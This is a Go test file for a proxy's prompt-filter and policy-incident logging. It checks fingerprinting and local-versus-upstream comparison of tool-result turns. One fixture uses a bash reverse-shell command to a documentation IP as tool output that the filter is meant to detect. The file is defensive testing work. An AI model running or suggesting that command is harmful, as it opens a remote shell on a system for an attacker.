package proxy

import (
	"context"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"

	"github.com/codex2api/auth"
	"github.com/codex2api/database"
	"github.com/codex2api/security/promptfilter"
	"github.com/gin-gonic/gin"
)

func TestPromptPolicyLocalComparisonForToolResultTurns(t *testing.T) {
	// completed marks every given segment's layer as synchronously inspected.
	completed := func(segments ...promptfilter.Segment) promptRuleLearningEvidence {
		var inspected promptfilter.GuardOriginSet
		for _, segment := range segments {
			inspected = inspected.With(segment.Origin)
		}
		return promptRuleLearningEvidence{
			EvaluationState:      database.PromptPolicyEvaluationCompleted,
			Action:               promptfilter.ActionAllow,
			Envelope:             promptfilter.RequestEnvelope{Segments: segments},
			SyncInspectedOrigins: inspected,
		}
	}
	// uninspected carries the same text in layers that were off or deferred.
	uninspected := func(segments ...promptfilter.Segment) promptRuleLearningEvidence {
		captured := completed(segments...)
		captured.SyncInspectedOrigins = 0
		return captured
	}
	segment := func(origin promptfilter.SegmentOrigin, text string) promptfilter.Segment {
		return promptfilter.Segment{Origin: origin, Text: text, Trust: promptfilter.SegmentTrustClientSupplied}
	}
	cases := []struct {
		name      string
		captured  promptRuleLearningEvidence
		available bool
		want      string
	}{
		{"current_user_prompt", completed(segment(promptfilter.OriginCurrentUser, "prompt")), true, database.PromptPolicyComparisonConfirmedMiss},
		{"tool_output_only", completed(segment(promptfilter.OriginToolOutput, "synthetic tool result")), false, database.PromptPolicyComparisonConfirmedMiss},
		{"tool_arguments_only", completed(segment(promptfilter.OriginToolArguments, `{"cmd":"ls"}`)), false, database.PromptPolicyComparisonConfirmedMiss},
		{"history_only", completed(segment(promptfilter.OriginHistory, "earlier turn")), false, database.PromptPolicyComparisonConfirmedMiss},
		{"tool_output_not_inspected", uninspected(segment(promptfilter.OriginToolOutput, "synthetic tool result")), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"tool_arguments_not_inspected", uninspected(segment(promptfilter.OriginToolArguments, `{"cmd":"ls"}`)), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"history_not_inspected", uninspected(segment(promptfilter.OriginHistory, "earlier turn")), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"only_system_inspected", func() promptRuleLearningEvidence {
			captured := completed(segment(promptfilter.OriginSystem, "fixed system prompt"), segment(promptfilter.OriginToolOutput, "synthetic tool result"))
			captured.SyncInspectedOrigins = promptfilter.GuardOriginSet(0).With(promptfilter.OriginSystem)
			return captured
		}(), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"current_user_prompt_aux_not_inspected", func() promptRuleLearningEvidence {
			captured := uninspected(segment(promptfilter.OriginCurrentUser, "prompt"), segment(promptfilter.OriginToolOutput, "synthetic tool result"))
			captured.SyncInspectedOrigins = promptfilter.GuardOriginSet(0).With(promptfilter.OriginCurrentUser)
			return captured
		}(), true, database.PromptPolicyComparisonConfirmedMiss},
		{"blank_tool_output", completed(segment(promptfilter.OriginToolOutput, "  \n ")), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"system_only", completed(segment(promptfilter.OriginSystem, "fixed system prompt")), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"no_segments", completed(), false, database.PromptPolicyComparisonEvidenceUnavailable},
		{"local_hit", func() promptRuleLearningEvidence {
			captured := completed(segment(promptfilter.OriginToolOutput, "synthetic tool result"))
			captured.AuditScore = 10
			return captured
		}(), false, database.PromptPolicyComparisonLocalDetected},
		{"not_run", promptRuleLearningEvidence{
			EvaluationState: database.PromptPolicyEvaluationNotRun,
			Envelope:        promptfilter.RequestEnvelope{Segments: []promptfilter.Segment{segment(promptfilter.OriginToolOutput, "synthetic tool result")}},
		}, false, database.PromptPolicyComparisonNotComparable},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := promptPolicyLocalComparison(tc.captured, tc.available); got != tc.want {
				t.Fatalf("promptPolicyLocalComparison() = %q, want %q", got, tc.want)
			}
		})
	}
}

func TestPromptPolicyAuxiliaryFingerprintTextUsesClientToolSegmentsOnly(t *testing.T) {
	envelope := promptfilter.RequestEnvelope{Segments: []promptfilter.Segment{
		{Origin: promptfilter.OriginSystem, Text: "system text", Trust: promptfilter.SegmentTrustClientSupplied},
		{Origin: promptfilter.OriginHistory, Text: "history text", Trust: promptfilter.SegmentTrustClientSupplied},
		{Origin: promptfilter.OriginToolOutput, Text: "injected template output", Trust: promptfilter.SegmentTrustServerInjected},
		{Origin: promptfilter.OriginToolArguments, Text: `{"path":"main.go"}`, Trust: promptfilter.SegmentTrustClientSupplied},
		{Origin: promptfilter.OriginToolOutput, Text: "client tool output token sk-1234567890abcdef", Trust: promptfilter.SegmentTrustClientSupplied},
	}}
	got := promptPolicyAuxiliaryFingerprintText(envelope)
	for _, want := range []string{`{"path":"main.go"}`, "client tool output"} {
		if !strings.Contains(got, want) {
			t.Fatalf("fingerprint text %q missing %q", got, want)
		}
	}
	for _, unwanted := range []string{"system text", "history text", "injected template output", "sk-1234567890abcdef"} {
		if strings.Contains(got, unwanted) {
			t.Fatalf("fingerprint text %q contains %q", got, unwanted)
		}
	}
	huge := promptfilter.RequestEnvelope{Segments: []promptfilter.Segment{
		{Origin: promptfilter.OriginToolOutput, Text: strings.Repeat("工具输出", 20000), Trust: promptfilter.SegmentTrustClientSupplied},
		{Origin: promptfilter.OriginToolOutput, Text: strings.Repeat("more output ", 5000), Trust: promptfilter.SegmentTrustClientSupplied},
	}}
	if got := promptPolicyAuxiliaryFingerprintText(huge); len(got) > promptPolicyLearningPromptBytes+1 {
		t.Fatalf("fingerprint text bytes = %d, want bounded near %d", len(got), promptPolicyLearningPromptBytes)
	}
}

func newPromptPolicyAuxTestHandler(t *testing.T) (*Handler, *database.DB) {
	t.Helper()
	db, err := database.New("sqlite", filepath.Join(t.TempDir(), "cyber-tool-turn.db"))
	if err != nil {
		t.Fatalf("database.New(sqlite) error: %v", err)
	}
	t.Cleanup(func() { _ = db.Close() })
	store := auth.NewStore(nil, nil, &database.SystemSettings{
		MaxConcurrency: 2, PromptFilterEnabled: true, PromptFilterMode: promptfilter.ModeBlock,
		PromptFilterThreshold: 50, PromptFilterMaxTextLength: promptfilter.DefaultMaxTextLength,
		PromptFilterCustomPatterns: "[]", PromptFilterDisabledPatterns: "[]",
	})
	return NewHandler(store, db, nil, nil), db
}

func promptPolicyEvidenceMetadata(t *testing.T, db *database.DB, incident *database.PromptPolicyIncident) string {
	t.Helper()
	evidence, err := db.ListPromptRuleCandidateEvidence(context.Background(), incident.CandidateID, 10)
	if err != nil || len(evidence) == 0 {
		t.Fatalf("ListPromptRuleCandidateEvidence len=%d err=%v", len(evidence), err)
	}
	return evidence[0].MetadataJSON
}

func TestUpstreamCyberPolicyToolResultTurnIsConfirmedMissWithToolFingerprint(t *testing.T) {
	gin.SetMode(gin.TestMode)
	handler, db := newPromptPolicyAuxTestHandler(t)
	insufficient := promptfilter.StableEvidenceFingerprint("cyber-insufficient", "/v1/responses\x00responses\x00openai\x00cyber_policy")
	record := func(requestID, toolOutput string) *database.PromptPolicyIncident {
		t.Helper()
		ctx, _ := gin.CreateTestContext(httptest.NewRecorder())
		ctx.Request = httptest.NewRequest(http.MethodPost, "/v1/responses", nil)
		ctx.Request.Header.Set("X-Request-ID", requestID)
		handler.capturePromptRuleLearningEvidence(ctx, "/v1/responses", "gpt-5.5", promptGuardEvaluation{
			Envelope: promptfilter.RequestEnvelope{
				Endpoint: "/v1/responses", Protocol: promptfilter.ProtocolResponses, ModelFamily: promptfilter.ModelFamilyOpenAI,
				Segments: []promptfilter.Segment{
					{Origin: promptfilter.OriginToolArguments, Role: "tool", Text: `{"cmd":"cat report.txt"}`, Trust: promptfilter.SegmentTrustClientSupplied},
					{Origin: promptfilter.OriginToolOutput, Role: "tool", Text: toolOutput, Trust: promptfilter.SegmentTrustClientSupplied},
				},
			},
			Decision: promptfilter.Decision{
				Action:               promptfilter.ActionAllow,
				SyncInspectedOrigins: promptfilter.GuardOriginSet(0).With(promptfilter.OriginToolArguments).With(promptfilter.OriginToolOutput),
			},
			Verdict: promptfilter.Verdict{Enabled: true, Action: promptfilter.ActionAllow, Threshold: 50},
		})
		incidentID, accepted := handler.logUpstreamCyberPolicy(ctx, "/v1/responses", "gpt-5.5", []byte(`{"error":{"code":"cyber_policy"}}`))
		if !accepted || incidentID == "" {
			t.Fatalf("incident enqueue accepted=%t id=%q", accepted, incidentID)
		}
		waitPromptFilterAuditIdle(t, db)
		incident, err := db.GetPromptPolicyIncident(context.Background(), incidentID)
		if err != nil {
			t.Fatalf("GetPromptPolicyIncident: %v", err)
		}
		return incident
	}

	first := record("tool-turn-1", "synthetic tool output alpha")
	if first.LocalEvaluationState != database.PromptPolicyEvaluationCompleted || first.LocalComparison != database.PromptPolicyComparisonConfirmedMiss || !first.LocalMiss {
		t.Fatalf("tool-result turn comparison = state %q comparison %q miss %t, want completed/confirmed_miss", first.LocalEvaluationState, first.LocalComparison, first.LocalMiss)
	}
	if first.PromptAvailable || first.PromptText != "" {
		t.Fatalf("tool-result turn invented a current-user prompt: available=%t text=%q", first.PromptAvailable, first.PromptText)
	}
	if first.PromptFingerprint == "" || first.PromptFingerprint == insufficient {
		t.Fatalf("tool-result turn fingerprint = %q, want tool-text fingerprint outside the insufficient bucket", first.PromptFingerprint)
	}
	wantFingerprint := promptfilter.PromptEvidenceFingerprint(promptPolicyAuxiliaryFingerprintText(promptfilter.RequestEnvelope{Segments: []promptfilter.Segment{
		{Origin: promptfilter.OriginToolArguments, Text: `{"cmd":"cat report.txt"}`, Trust: promptfilter.SegmentTrustClientSupplied},
		{Origin: promptfilter.OriginToolOutput, Text: "synthetic tool output alpha", Trust: promptfilter.SegmentTrustClientSupplied},
	}}))
	if first.PromptFingerprint != wantFingerprint {
		t.Fatalf("tool-result turn fingerprint = %q, want %q", first.PromptFingerprint, wantFingerprint)
	}
	if metadata := promptPolicyEvidenceMetadata(t, db, first); !strings.Contains(metadata, `"evidence_quality":"context_only"`) || !strings.Contains(metadata, "synthetic tool output alpha") {
		t.Fatalf("tool-result evidence metadata = %s", metadata)
	}

	if repeated := record("tool-turn-2", "synthetic tool output alpha"); repeated.PromptFingerprint != first.PromptFingerprint {
		t.Fatalf("same tool turn fingerprint = %q, want %q", repeated.PromptFingerprint, first.PromptFingerprint)
	}
	if other := record("tool-turn-3", "synthetic tool output beta"); other.PromptFingerprint == first.PromptFingerprint {
		t.Fatal("different tool outputs shared one fingerprint")
	}
}

func TestUpstreamCyberPolicyFallbackKeepsToolContextWithoutPrompt(t *testing.T) {
	gin.SetMode(gin.TestMode)
	handler, db := newPromptPolicyAuxTestHandler(t)
	body := []byte(`{"model":"gpt-5.5","input":[{"type":"function_call_output","call_id":"call_1","output":"synthetic fallback tool output"}]}`)
	ctx, _ := gin.CreateTestContext(httptest.NewRecorder())
	ctx.Request = httptest.NewRequest(http.MethodPost, "/v1/responses", nil)
	ctx.Set("raw_body", body)

	captured, available := handler.capturePromptRuleLearningEvidenceOnUpstreamFailure(ctx, "/v1/responses", "gpt-5.5")
	if available || captured.Text != "" {
		t.Fatalf("fallback reported an unavailable prompt as available: available=%t text=%q", available, captured.Text)
	}
	if captured.EvaluationState != database.PromptPolicyEvaluationNotRun || !promptPolicyEnvelopeHasAuxiliaryText(captured.Envelope) {
		t.Fatalf("fallback did not keep tool context: state=%q envelope=%+v", captured.EvaluationState, captured.Envelope)
	}
	incidentID, accepted := handler.logUpstreamCyberPolicy(ctx, "/v1/responses", "gpt-5.5", []byte(`{"error":{"code":"cyber_policy"}}`))
	if !accepted || incidentID == "" {
		t.Fatalf("incident enqueue accepted=%t id=%q", accepted, incidentID)
	}
	waitPromptFilterAuditIdle(t, db)
	incident, err := db.GetPromptPolicyIncident(context.Background(), incidentID)
	if err != nil {
		t.Fatalf("GetPromptPolicyIncident: %v", err)
	}
	if incident.LocalEvaluationState != database.PromptPolicyEvaluationNotRun || incident.LocalComparison != database.PromptPolicyComparisonNotComparable || incident.PromptAvailable {
		t.Fatalf("fallback incident = state %q comparison %q available %t", incident.LocalEvaluationState, incident.LocalComparison, incident.PromptAvailable)
	}
	if incident.PromptFingerprint == "" || incident.PromptFingerprint == promptfilter.StableEvidenceFingerprint("cyber-insufficient", "/v1/responses\x00"+incident.Protocol+"\x00"+incident.Provider+"\x00cyber_policy") {
		t.Fatalf("fallback tool turn fell into the insufficient bucket: %q", incident.PromptFingerprint)
	}
	if metadata := promptPolicyEvidenceMetadata(t, db, incident); !strings.Contains(metadata, `"evidence_quality":"context_only"`) || !strings.Contains(metadata, "synthetic fallback tool output") {
		t.Fatalf("fallback evidence metadata = %s", metadata)
	}
}

// Historical settings alone cannot turn an unreviewed tool result into a
// hit or miss. Explicit historical snapshots still retain their comparisons.
func TestUpstreamCyberPolicyToolResultTurnComparisonFollowsSynchronousInspection(t *testing.T) {
	gin.SetMode(gin.TestMode)
	benignBody := []byte(`{"model":"gpt-5.5","input":[` +
		`{"type":"function_call","call_id":"call_1","name":"shell","arguments":"{\"cmd\":\"cat report.txt\"}"},` +
		`{"type":"function_call_output","call_id":"call_1","output":"synthetic tool output alpha"}]}`)
	detectedBody := []byte(`{"model":"gpt-5.5","input":[` +
		`{"type":"function_call","call_id":"call_1","name":"shell","arguments":"{\"cmd\":\"cat report.txt\"}"},` +
		`{"type":"function_call_output","call_id":"call_1","output":"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"}]}`)

	balanced := promptfilter.DefaultConfig()
	balanced.Enabled = true
	balanced.Mode = promptfilter.ModeBlock
	balanced.LogMatches = true
	balanced.Advanced.Enforcement.ConversationLockEnabled = false
	balanced = promptfilter.NormalizeConfig(balanced)

	asyncShadow := promptGuardV2ProductionLayerConfig()
	asyncShadow.Advanced.Guard.Performance.AsyncShadowAuxiliaryEnabled = true
	asyncShadow = promptfilter.NormalizeConfig(asyncShadow)

	cases := []struct {
		name        string
		cfg         promptfilter.Config
		body        []byte
		want        string
		wantOutcome string
		wantText    string
	}{
		{"balanced_inherit", balanced, benignBody, database.PromptPolicyComparisonEvidenceUnavailable, database.PromptPolicyOutcomeNoHit, "synthetic tool output alpha"},
		{"shadow_async_audit", asyncShadow, benignBody, database.PromptPolicyComparisonConfirmedMiss, database.PromptPolicyOutcomeNoHit, "synthetic tool output alpha"},
		{"shadow_async_audit_detected", asyncShadow, detectedBody, database.PromptPolicyComparisonLocalDetected, database.PromptPolicyOutcomeAuditHit, "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"},
		{"production_layers", promptGuardV2ProductionLayerConfig(), benignBody, database.PromptPolicyComparisonConfirmedMiss, database.PromptPolicyOutcomeNoHit, "synthetic tool output alpha"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			wantFingerprint := promptfilter.PromptEvidenceFingerprint(promptPolicyAuxiliaryFingerprintText(promptfilter.RequestEnvelope{Segments: []promptfilter.Segment{
				{Origin: promptfilter.OriginToolArguments, Text: `{"cmd":"cat report.txt"}`, Trust: promptfilter.SegmentTrustClientSupplied},
				{Origin: promptfilter.OriginToolOutput, Text: tc.wantText, Trust: promptfilter.SegmentTrustClientSupplied},
			}}))
			handler, db := newPromptPolicyAuxTestHandler(t)
			handler.store.SetPromptFilterConfig(tc.cfg)
			ctx, _ := gin.CreateTestContext(httptest.NewRecorder())
			ctx.Request = httptest.NewRequest(http.MethodPost, "/v1/responses", nil)
			ctx.Request.Header.Set("X-Request-ID", "tool-turn-"+tc.name)
			ctx.Set("raw_body", tc.body)
			if blocked := handler.inspectPromptFilterOpenAI(ctx, tc.body, "/v1/responses", "gpt-5.5"); blocked {
				t.Fatal("synthetic tool-result turn was blocked locally")
			}
			assertPromptEvidenceBuilds(t, ctx, 0)
			incidentID, accepted := handler.logUpstreamCyberPolicy(ctx, "/v1/responses", "gpt-5.5", []byte(`{"error":{"code":"cyber_policy"}}`))
			assertPromptEvidenceBuilds(t, ctx, 1)
			if !accepted || incidentID == "" {
				t.Fatalf("incident enqueue accepted=%t id=%q", accepted, incidentID)
			}
			waitPromptFilterAuditIdle(t, db)
			incident, err := db.GetPromptPolicyIncident(context.Background(), incidentID)
			if err != nil {
				t.Fatalf("GetPromptPolicyIncident: %v", err)
			}
			if incident.LocalEvaluationState != database.PromptPolicyEvaluationNotRun || incident.LocalComparison != database.PromptPolicyComparisonNotComparable || incident.LocalOutcome != database.PromptPolicyOutcomeNoHit || incident.LocalMiss || incident.LocalAction != "" || incident.LocalScore != nil || incident.LocalAuditScore != nil {
				t.Fatal("historical settings produced a synthetic local review")
			}
			if incident.PromptAvailable {
				t.Fatal("tool-result turn reported a current-user prompt")
			}
			if incident.PromptFingerprint != wantFingerprint {
				t.Fatalf("fingerprint = %q, want the tool-text fingerprint %q", incident.PromptFingerprint, wantFingerprint)
			}

			historical, _ := gin.CreateTestContext(httptest.NewRecorder())
			historical.Request = httptest.NewRequest(http.MethodPost, "/v1/responses", nil)
			historical.Set("raw_body", tc.body)
			decision := promptfilter.Decision{Action: promptfilter.ActionAllow}
			if tc.cfg.Advanced.Guard.Layers.ToolOutput.Mode == promptfilter.GuardModeShadow {
				decision.SyncInspectedOrigins = decision.SyncInspectedOrigins.With(promptfilter.OriginToolOutput)
			}
			if tc.name == "shadow_async_audit_detected" {
				decision.AuditScore = 10
			}
			handler.capturePromptRuleLearningEvidence(historical, "/v1/responses", "gpt-5.5", promptGuardEvaluation{
				Envelope: historicalEvidenceEnvelope(handler, tc.body),
				Decision: decision,
				Verdict:  promptfilter.Verdict{Enabled: true, Action: promptfilter.ActionAllow},
			})
			id, ok := handler.logUpstreamCyberPolicy(historical, "/v1/responses", "gpt-5.5", []byte(`{"error":{"code":"cyber_policy"}}`))
			if !ok || id == "" {
				t.Fatal("historical incident enqueue failed")
			}
			waitPromptFilterAuditIdle(t, db)
			prior, err := db.GetPromptPolicyIncident(context.Background(), id)
			if err != nil {
				t.Fatal(err)
			}
			if prior.LocalEvaluationState != database.PromptPolicyEvaluationCompleted || prior.LocalComparison != tc.want || prior.LocalOutcome != tc.wantOutcome || prior.PromptAvailable || prior.PromptFingerprint != wantFingerprint {
				t.Fatalf("historical comparison = %q/%q/%q fingerprint=%q", prior.LocalEvaluationState, prior.LocalComparison, prior.LocalOutcome, prior.PromptFingerprint)
			}
		})
	}
}
